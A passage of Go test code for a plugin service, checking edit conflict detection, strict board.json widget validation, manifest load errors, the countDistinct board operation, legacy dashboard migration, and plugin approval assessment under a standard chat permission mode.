		if _, err := fixture.catalog.Call(standardChatCtx, "plugin.edit", "", editArgs); !errors.Is(err, errors.ErrConflict) {
			t.Fatalf("auto-approved plugin.edit after concurrent edit must fail with ErrConflict, got %v", err)
		}
		if !interleaved {
			t.Fatalf("expected interleaving hook to run")
		}
		diskHTML, err := os.ReadFile(filepath.Join(created.DirPath, "index.html"))
		if err != nil || string(diskHTML) != "<h1>Concurrent</h1>" {
			t.Fatalf("disk must preserve concurrent edit after rejected stale edit, got %q err=%v", string(diskHTML), err)
		}
		_ = tblID

		fixture.catalog.SetPluginApprovalAssessor(fixture.service)
		unbound, err := fixture.service.CreateLocal(interactiveChatCtx(fixture.ctx, "chat_m3_unbound"), PluginCreateInput{
			Name:  "unbound-ok-ui",
			Title: "Unbound OK UI",
			UI:    &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Entry: "index.html"}}},
			Files: map[string]string{"index.html": "<h1>Unbound</h1>"},
		})
		if err != nil {
			t.Fatal(err)
		}
		unboundEditArgs := raw(t, map[string]any{
			"name":          unbound.Package,
			"ifMatchDigest": unbound.Digest,
			"ops": []map[string]any{
				{"op": "replace", "path": "index.html", "oldText": "Unbound", "newText": "Unbound2"},
			},
		})
		if _, err := fixture.catalog.Call(standardChatCtx, "plugin.edit", "", unboundEditArgs); err != nil {
			t.Fatalf("unbound zero-privilege plugin.edit must still succeed without approval, got %v", err)
		}
	})
}

func TestM7BoardStrictFieldsAndUpdateAssessment(t *testing.T) {
	t.Parallel()
	databasetest.RunBackends(t, func(t *testing.T, handle *database.Handle) {
		fixture := setup(t, handle)
		fixture.service.SetAutoApprove(false)
		fixture.catalog.SetPluginApprovalAssessor(fixture.service)
		chatCtx := interactiveChatCtx(fixture.ctx, "chat_m7_strict")
		standardChatCtx := morningtool.WithPermissionMode(chatCtx, model.ChatPermissionStandard)
		standardChatCtx = morningtool.WithCallGuard(standardChatCtx, morningtool.ChatPermissionGuard(func(context.Context) string { return model.ChatPermissionStandard }))

		if _, err := fixture.service.CreateLocal(chatCtx, PluginCreateInput{
			Name:  "omitted-fields-board",
			Title: "Omitted Fields Board",
			UI:    &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Board: "board.json"}}},
			Files: map[string]string{
				"board.json": `{"widgets":[{"id":"w1","type":"kpi","title":"Unconfigured"}]}`,
			},
		}); err != nil {
			t.Fatalf("omitted version/op/tableID must remain valid: %v", err)
		}

		strictInvalid := []struct {
			label   string
			content string
		}{
			{"explicit version 0", `{"version":0,"widgets":[{"id":"w1","type":"kpi","title":"Bad"}]}`},
			{"explicit empty op", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"Bad","op":""}]}`},
			{"explicit empty tableID", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"Bad","tableID":""}]}`},
			{"whitespace padded type", `{"version":1,"widgets":[{"id":"w1","type":" kpi ","title":"Bad"}]}`},
		}
		for _, tc := range strictInvalid {
			if _, err := fixture.service.CreateLocal(chatCtx, PluginCreateInput{
				Name:  "strict-bad-board",
				Title: "Strict Bad Board",
				UI:    &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Board: "board.json"}}},
				Files: map[string]string{"board.json": tc.content},
			}); err == nil {
				t.Fatalf("M7 %s: expected CreateLocal to reject invalid board.json", tc.label)
			}
			srcDir := filepath.Join(t.TempDir(), "strict-preview")
			if err := os.MkdirAll(srcDir, 0o755); err != nil {
				t.Fatal(err)
			}
			mBytes, _ := json.Marshal(model.PluginManifest{
				Name:        "strict-preview",
				Version:     "1.0.0",
				Description: "Strict preview",
				UI:          &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Board: "board.json"}}},
			})
			if err := os.WriteFile(filepath.Join(srcDir, "plugin.json"), mBytes, 0o644); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(filepath.Join(srcDir, "board.json"), []byte(tc.content), 0o644); err != nil {
				t.Fatal(err)
			}
			if _, err := fixture.service.PreviewSource(fixture.ctx, srcDir); err == nil {
				t.Fatalf("M7 %s: expected PreviewSource to reject invalid board.json", tc.label)
			}
		}

		trackedDir := filepath.Join(t.TempDir(), "tracked-board")
		if err := os.MkdirAll(trackedDir, 0o755); err != nil {
			t.Fatal(err)
		}
		trackedManifest, _ := json.Marshal(model.PluginManifest{
			Name:        "tracked-board",
			Version:     "1.0.0",
			Description: "Tracked board",
			UI:          &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Board: "board.json"}}},
		})
		if err := os.WriteFile(filepath.Join(trackedDir, "plugin.json"), trackedManifest, 0o644); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(trackedDir, "board.json"), []byte(`{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"OK"}]}`), 0o644); err != nil {
			t.Fatal(err)
		}
		trackedPreview, err := fixture.service.PreviewSource(fixture.ctx, trackedDir)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := fixture.service.InstallSourceWithOptions(fixture.ctx, trackedDir, model.PluginInstallSourceOptions{
			ApprovedDigest: trackedPreview.Digest,
		}); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(trackedDir, "board.json"), []byte(`{"version":1,"widgets":[{"id":"w1","type":"metric","title":"Invalid"}]}`), 0o644); err != nil {
			t.Fatal(err)
		}
		updateArgs := raw(t, map[string]any{"op": "update", "names": []string{"tracked-board"}})
		if _, err := fixture.service.AssessPluginToolApproval(standardChatCtx, "plugin.install", updateArgs); err == nil {
			t.Fatalf("M7: AssessPluginToolApproval(plugin.install op=update) must reject invalid board.json")
		}
		if _, err := fixture.catalog.Call(standardChatCtx, "plugin.install", "", updateArgs); err == nil || isApprovalDeferred(err) {
			t.Fatalf("M7: plugin.install(op=update) with invalid board must error before approval, got %v", err)
		}
	})
}

func TestM9UnregisteredManifestValidation(t *testing.T) {
	t.Parallel()
	databasetest.RunBackends(t, func(t *testing.T, handle *database.Handle) {
		fixture := setup(t, handle)
		if err := os.MkdirAll(fixture.service.directory, 0o755); err != nil {
			t.Fatal(err)
		}

		emptyVerDir := filepath.Join(fixture.service.directory, "empty-app")
		if err := os.MkdirAll(emptyVerDir, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(emptyVerDir, "plugin.json"), []byte(`{"name":"empty-app","version":"","execution":"sandboxed-ui"}`), 0o644); err != nil {
			t.Fatal(err)
		}

		noContribDir := filepath.Join(fixture.service.directory, "no-contrib")
		if err := os.MkdirAll(noContribDir, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(noContribDir, "plugin.json"), []byte(`{"name":"no-contrib","version":"1.0.0","execution":"sandboxed-ui"}`), 0o644); err != nil {
			t.Fatal(err)
		}

		validDir := filepath.Join(fixture.service.directory, "valid-unreg")
		if err := os.MkdirAll(validDir, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(validDir, "plugin.json"), []byte(`{"name":"valid-unreg","version":"1.0.0","description":"Valid local","ui":{"pages":[{"id":"main","title":"Main","entry":"index.html"}]}}`), 0o644); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(validDir, "index.html"), []byte("<h1>Valid</h1>"), 0o644); err != nil {
			t.Fatal(err)
		}

		if err := fixture.service.reconcileDiskPackages(fixture.ctx, true); err != nil {
			t.Fatalf("reconcileDiskPackages: %v", err)
		}
		list, err := fixture.service.ManagementList(fixture.ctx)
		if err != nil {
			t.Fatalf("ManagementList: %v", err)
		}
		byName := make(map[string]model.PluginSummary, len(list))
		for _, d := range list {
			byName[d.Name] = d
		}
		if got, ok := byName["empty-app"]; ok && got.LoadError == "" {
			t.Fatalf("empty-app must not load cleanly without plugin.json: %+v", got)
		}
		if got, ok := byName["no-contrib"]; !ok || got.LoadError == "" {
			t.Fatalf("no-contrib must be registered with LoadError, got %+v ok=%v", got, ok)
		}
		if got, ok := byName["valid-unreg"]; !ok || got.LoadError != "" {
			t.Fatalf("valid-unreg must load cleanly without LoadError, got %+v ok=%v", got, ok)
		}
	})
}

func TestF1BoardCountDistinctAndSkillDoc(t *testing.T) {
	t.Parallel()
	if !strings.Contains(MorningViewBuiltinSkill().Content, "countDistinct") {
		t.Fatalf("F1: morning-view skill doc must list countDistinct")
	}
	databasetest.RunBackends(t, func(t *testing.T, handle *database.Handle) {
		fixture := setup(t, handle)
		fixture.service.SetAutoApprove(true)
		wsCtx := auth.WithPrincipal(fixture.ctx, &auth.Principal{Subject: auth.LocalAdmin, Kind: auth.LocalAdmin, Admin: true})
		chatCtx := interactiveChatCtx(fixture.ctx, "chat_f1_distinct")

		tblRes, err := fixture.workspace.CreateTable(wsCtx, jsontext.Value(`{
			"path": "/data/f1-events.data",
			"fields": [
				{"name": "Name", "kind": "text", "primary": true},
				{"name": "Owner", "kind": "text"}
			]
		}`), "")
		if err != nil {
			t.Fatalf("CreateTable: %v", err)
		}
		tableID := tblRes.Items[0].NodeID
		var ownerFieldID string
		if err := fixture.store.WorkspaceRead(fixture.ctx, func(tx *db.WorkspaceTx) error {
			defRow, dErr := tx.Definition(tableID)
			if dErr != nil {
				return dErr
			}
			def, decErr := defRow.Definition.Decode[model.TableDefinition]()
			if decErr != nil {
				return decErr
			}
			for _, f := range def.Fields {
				if f.Name == "Owner" {
					ownerFieldID = string(f.ID)
				}
			}
			return nil
		}); err != nil {
			t.Fatal(err)
		}

		created, err := fixture.service.CreateLocal(chatCtx, PluginCreateInput{
			Name:  "f1-distinct-board",
			Title: "F1 Distinct Board",
			UI:    &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Board: "board.json"}}},
			Files: map[string]string{
				"board.json": `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"Total","op":"count","tableID":"` + string(tableID) + `"}]}`,
			},
		})
		if err != nil {
			t.Fatalf("CreateLocal: %v", err)
		}

		putRes, err := fixture.service.PutBoard(fixture.ctx, created.Package, "main", model.PluginBoardWriteInput{
			IfMatchDigest: created.Digest,
			Board: jsontext.Value(`{
				"version": 1,
				"widgets": [
					{"id":"w1","type":"kpi","title":"Unique Owners","op":"countDistinct","tableID":"` + string(tableID) + `","fieldID":"` + ownerFieldID + `"}
				]
			}`),
		})
		if err != nil {
			t.Fatalf("F1: PutBoard with op=countDistinct must succeed, got %v", err)
		}

		gotBoard, err := fixture.service.GetBoard(fixture.ctx, created.Package, "main")
		if err != nil {
			t.Fatalf("F1: GetBoard with op=countDistinct must succeed, got %v", err)
		}
		if !strings.Contains(string(gotBoard.Board), `"countDistinct"`) || !strings.Contains(string(gotBoard.ResolvedBoard), `"countDistinct"`) {
			t.Fatalf("F1: expected countDistinct in GetBoard output, got board=%s resolved=%s", gotBoard.Board, gotBoard.ResolvedBoard)
		}

		if _, err := fixture.service.PutBoard(fixture.ctx, created.Package, "main", model.PluginBoardWriteInput{
			IfMatchDigest: putRes.Digest,
			Board: jsontext.Value(`{
				"version": 1,
				"widgets": [{"id":"w1","type":"kpi","title":"Median","op":"median","tableID":"` + string(tableID) + `"}]
			}`),
		}); err == nil || !strings.Contains(err.Error(), "countDistinct") {
			t.Fatalf("F1: PutBoard with op=median must fail with error listing countDistinct, got %v", err)
		}

		var legacyOKID, legacyBadID base.WorkspaceNodeID
		if err := fixture.store.WorkspaceWrite(fixture.ctx, func(tx *db.WorkspaceTx) error {
			okNode, nErr := tx.CreateNode("/F1 Distinct Legacy", "dashboard", `{
				"version": 1,
				"widgets": [{"id":"w1","type":"kpi","title":"Distinct Owners","op":"countDistinct","tableID":"`+string(tableID)+`","fieldID":"`+ownerFieldID+`"}]
			}`)
			if nErr != nil {
				return nErr
			}
			legacyOKID = okNode.ID
			badNode, nErr := tx.CreateNode("/F1 Bad Legacy", "dashboard", `{
				"version": 1,
				"widgets": [{"id":"w1","type":"kpi","title":"Median","op":"median","tableID":"`+string(tableID)+`"}]
			}`)
			if nErr != nil {
				return nErr
			}
			legacyBadID = badNode.ID
			return nil
		}); err != nil {
			t.Fatal(err)
		}

		mig, err := fixture.service.MigrateLegacyDashboard(fixture.ctx, legacyOKID, "f1-migrated-distinct")
		if err != nil {
			t.Fatalf("F1: MigrateLegacyDashboard with op=countDistinct must succeed, got %v", err)
		}
		migBoard, err := fixture.service.GetBoard(fixture.ctx, mig.Name, "main")
		if err != nil {
			t.Fatalf("F1: GetBoard on migrated countDistinct board failed: %v", err)
		}
		if !strings.Contains(string(migBoard.Board), `"countDistinct"`) {
			t.Fatalf("F1: migrated board missing countDistinct: %s", migBoard.Board)
		}

		if _, err := fixture.service.MigrateLegacyDashboard(fixture.ctx, legacyBadID, "f1-migrated-bad"); err == nil || !strings.Contains(err.Error(), "countDistinct") {
			t.Fatalf("F1: MigrateLegacyDashboard with op=median must fail listing countDistinct, got %v", err)
		}
	})
}

func TestF2BoardLenientReadAndStrictWrite(t *testing.T) {
	t.Parallel()
	databasetest.RunBackends(t, func(t *testing.T, handle *database.Handle) {
		fixture := setup(t, handle)
		fixture.service.SetAutoApprove(false)
		fixture.catalog.SetPluginApprovalAssessor(fixture.service)
		chatCtx := interactiveChatCtx(fixture.ctx, "chat_f2_read")
		standardChatCtx := morningtool.WithPermissionMode(chatCtx, model.ChatPermissionStandard)
		standardChatCtx = morningtool.WithCallGuard(standardChatCtx, morningtool.ChatPermissionGuard(func(context.Context) string { return model.ChatPermissionStandard }))

		storedCases := []struct {
			name    string
			content string
		}{
			{"legacy-empty-table", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"Unconfigured","tableID":""}]}`},
			{"legacy-empty-op", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"EmptyOp","op":""}]}`},
			{"legacy-null-title", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":null}]}`},
		}
		for _, tc := range storedCases {
			created, err := fixture.service.CreateLocal(chatCtx, PluginCreateInput{
				Name:  tc.name,
				Title: tc.name,
				UI:    &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Board: "board.json"}}},
				Files: map[string]string{
					"board.json": `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"Valid"}]}`,
				},
			})
			if err != nil {
				t.Fatalf("CreateLocal %s: %v", tc.name, err)
			}
			if err := os.WriteFile(filepath.Join(created.DirPath, "board.json"), []byte(tc.content), 0o644); err != nil {
				t.Fatal(err)
			}
			row, err := fixture.service.packageRow(fixture.ctx, tc.name)
			if err != nil {
				t.Fatal(err)
			}
			diskBundle, diskDigest, err := fixture.service.readBundleWithDigest(row)
			if err != nil {
				t.Fatal(err)
			}
			caps := ExtractCapabilities(diskBundle, diskDigest, scanBundle(diskBundle), nil)
			capsJSON, err := sqltype.EncodeJSON(caps)
			if err != nil {
				t.Fatal(err)
			}
			manifestJSON, err := sqltype.EncodeJSON(diskBundle.Manifest)
			if err != nil {
				t.Fatal(err)
			}
			if err := fixture.store.WorkspaceWrite(fixture.ctx, func(tx *db.WorkspaceTx) error {
				return tx.SavePluginApproval(tc.name, auth.LocalAdmin, capsJSON, manifestJSON, diskDigest, row.Epoch, true)
			}); err != nil {
				t.Fatal(err)
			}
			fixture.service.mu.Lock()
			delete(fixture.service.bundles, tc.name)
			fixture.service.mu.Unlock()

			res, err := fixture.service.GetBoard(fixture.ctx, tc.name, "main")
			if err != nil {
				t.Fatalf("F2 %s: already-stored board must open cleanly via GetBoard, got %v", tc.name, err)
			}
			if len(res.Board) == 0 || len(res.ResolvedBoard) == 0 {
				t.Fatalf("F2 %s: expected non-empty Board and ResolvedBoard, got %+v", tc.name, res)
			}
		}

		target, err := fixture.service.CreateLocal(chatCtx, PluginCreateInput{
			Name:  "f2-strict-target",
			Title: "F2 Strict Target",
			UI:    &model.PluginUI{Pages: []model.PluginUIPage{{ID: "main", Title: "Main", Board: "board.json"}}},
			Files: map[string]string{
				"board.json": `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"OK"}]}`,
			},
		})
		if err != nil {
			t.Fatalf("CreateLocal strict target: %v", err)
		}

		strictInvalid := []struct {
			label   string
			content string
		}{
			{"explicit version 0", `{"version":0,"widgets":[{"id":"w1","type":"kpi","title":"Bad"}]}`},
			{"explicit empty op", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"Bad","op":""}]}`},
			{"explicit empty tableID", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"Bad","tableID":""}]}`},
			{"whitespace padded type", `{"version":1,"widgets":[{"id":"w1","type":" kpi ","title":"Bad"}]}`},
			{"null title", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":null}]}`},
			{"duplicate id", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"A"},{"id":"w1","type":"kpi","title":"B"}]}`},
			{"unknown op", `{"version":1,"widgets":[{"id":"w1","type":"kpi","title":"Bad","op":"median"}]}`},
		}
		for _, tc := range strictInvalid {
			if _, err := fixture.service.PutBoard(fixture.ctx, target.Package, "main", model.PluginBoardWriteInput{
				IfMatchDigest: target.Digest,
				Board:         jsontext.Value(tc.content),
			}); err == nil {
				t.Fatalf("F2 %s: PutBoard must reject invalid board.json", tc.label)
			}
			if _, err := fixture.service.EditLocal(chatCtx, PluginEditInput{
				Name:          target.Package,
				IfMatchDigest: target.Digest,
				Ops:           []PluginEditOp{{Op: "putFile", Path: "board.json", Content: tc.content}},
			}); err == nil {
				t.Fatalf("F2 %s: EditLocal must reject invalid board.json", tc.label)
			}
			editArgs := raw(t, map[string]any{
				"name":          target.Package,
				"ifMatchDigest": target.Digest,
				"ops":           []map[string]any{{"op": "putFile", "path": "board.json", "content": tc.content}},
			})
			if _, err := fixture.service.AssessPluginToolApproval(standardChatCtx, "plugin.edit", editArgs); err == nil {
				t.Fatalf("F2 %s: AssessPluginToolApproval(plugin.edit) must reject invalid board.json", tc.label)
			}
		}
	})
}
